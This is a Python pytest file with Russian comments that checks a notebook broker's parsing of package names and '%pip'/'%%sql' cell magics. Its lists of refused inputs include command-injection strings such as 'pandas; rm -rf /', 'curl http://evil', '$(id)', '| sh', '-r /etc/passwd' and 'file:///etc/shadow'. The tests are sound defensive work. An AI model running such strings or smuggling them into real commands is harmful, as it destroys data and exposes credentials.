"""Брокер: разбор пользовательского ввода — имя пакета и магия ячейки.

Имя пакета — единственное пользовательское значение во всей цепочке, которое
доходит до аргументов команды. Поэтому большая часть набора — попытки провести
через него что-нибудь ещё: флаг, ссылку, путь, подстановку команды.
"""

import inspect
from typing import Final

import pytest

from app.features.lab.broker.magic import install_request, sql_request
from app.features.lab.limits import MAX_PACKAGES_PER_INSTALL
from app.features.lab.requirements import REQUIREMENT, RequirementError, parse_requirements

# Попытки провести через имя пакета что-нибудь ещё. Каждая обязана быть
# отвергнута разбором, а не экранированием: экранирование ошибается.
INJECTIONS: Final = [
    "pandas; rm -rf /",
    "pandas && curl http://evil",
    "pandas || id",
    "pandas | sh",
    "$(id)",
    "`id`",
    "--index-url=http://evil/simple",
    "-r /etc/passwd",
    "--editable=.",
    "../../../etc/passwd",
    "/etc/passwd",
    "http://evil/pkg.tar.gz",
    "https://evil/pkg.whl",
    "git+https://github.com/x/y",
    "file:///etc/shadow",
    "pandas\nnumpy",
    "pandas\r\n--target /",
    " ",
    "",
    "pkg==1.0 --no-deps",
    "pandas[extra]; echo",
    "..",
    ".",
    "-",
]


@pytest.mark.parametrize("attempt", INJECTIONS, ids=range(len(INJECTIONS)))
def test_injection_attempts_are_refused(attempt: str) -> None:
    """Ни одна попытка не должна разобраться как имя пакета."""
    with pytest.raises(RequirementError):
        parse_requirements([attempt])


@pytest.mark.parametrize(
    ("given", "expected"),
    [
        ("pandas", "pandas"),
        ("  numpy  ", "numpy"),
        ("scikit-learn", "scikit-learn"),
        ("pandas==2.2.3", "pandas==2.2.3"),
        ("pandas[performance]", "pandas[performance]"),
        ("pandas[perf,extra]==2.2.3", "pandas[perf,extra]==2.2.3"),
        ("zope.interface", "zope.interface"),
        ("Pillow", "Pillow"),
    ],
)
def test_real_names_survive(given: str, expected: str) -> None:
    assert parse_requirements([given]) == [expected]


def test_raw_string_never_reaches_the_result() -> None:
    """Строка читателя не попадает в argv даже проверенной.

    Разбор возвращает склеенное из разобранных частей — имени, extras и
    версии. Проверка на исходном тексте: он не должен добавляться в вывод ни
    одной ветвью, потому что проверка ошибается, а пересборка — нет.
    """
    source = inspect.getsource(parse_requirements)

    assert "built.append(requirement)" in source
    assert "built.append(item)" not in source
    assert "built.append(text)" not in source


def test_too_many_packages_are_refused() -> None:
    with pytest.raises(RequirementError):
        parse_requirements([f"pkg{i}" for i in range(MAX_PACKAGES_PER_INSTALL + 1)])


def test_empty_list_is_refused() -> None:
    with pytest.raises(RequirementError):
        parse_requirements([])


def test_long_name_is_refused() -> None:
    with pytest.raises(RequirementError):
        parse_requirements(["a" * 200])


def test_expression_is_anchored() -> None:
    """Выражение обязано быть привязано к обоим концам строки.

    Непривязанное совпало бы с началом строки и пропустило остаток —
    классический способ провести флаг следом за настоящим именем.
    """
    assert REQUIREMENT.pattern.startswith("^")
    assert REQUIREMENT.pattern.endswith("$")


# --- Магия ячейки --------------------------------------------------------


@pytest.mark.parametrize(
    ("code", "expected"),
    [
        ("%pip install pandas", ["pandas"]),
        ("!pip install pandas numpy", ["pandas", "numpy"]),
        ("  %pip install  scikit-learn  ", ["scikit-learn"]),
        ("%PIP INSTALL pandas", ["pandas"]),
    ],
)
def test_install_magic_is_recognised(code: str, expected: list[str]) -> None:
    assert install_request(code) == expected


@pytest.mark.parametrize(
    "code",
    [
        "print('привет')",
        "%pip install pandas\nprint(1)",
        "print(1)\n%pip install pandas",
        "%pip uninstall pandas",
        "%pip install pandas; rm -rf /",
        "%pip install pandas && id",
        "%pip install $(id)",
        "%pip install `id`",
        "%pip install pandas | sh",
        "import subprocess; subprocess.run(['pip', 'install', 'x'])",
    ],
)
def test_not_an_install_cell(code: str) -> None:
    """Смесь кода и установки не поддерживается, подстановки — тем более."""
    assert install_request(code) is None


def test_sql_magic_is_recognised() -> None:
    """Ячейка разбирается до отправки в песочницу: там исполнить её нечем."""
    cell = sql_request("%%sql --dataset online_retail --into rfm\nSELECT 1")

    assert cell is not None
    assert (cell.dataset, cell.name, cell.query) == ("online_retail", "rfm", "SELECT 1")


@pytest.mark.parametrize(
    "code",
    [
        "%%sql --into rfm\nSELECT 1",
        "%%sql --dataset online_retail\nSELECT 1",
        "%%sql --dataset online_retail --into rfm",
        "print('обычная ячейка')",
        "%%sql --dataset online_retail --into ../побег\nSELECT 1",
    ],
    ids=["без набора", "без имени", "без запроса", "не магия", "имя не имя"],
)
def test_not_a_sql_cell(code: str) -> None:
    """Что не разобралось — исполняется обычным кодом и падает понятно."""
    assert sql_request(code) is None
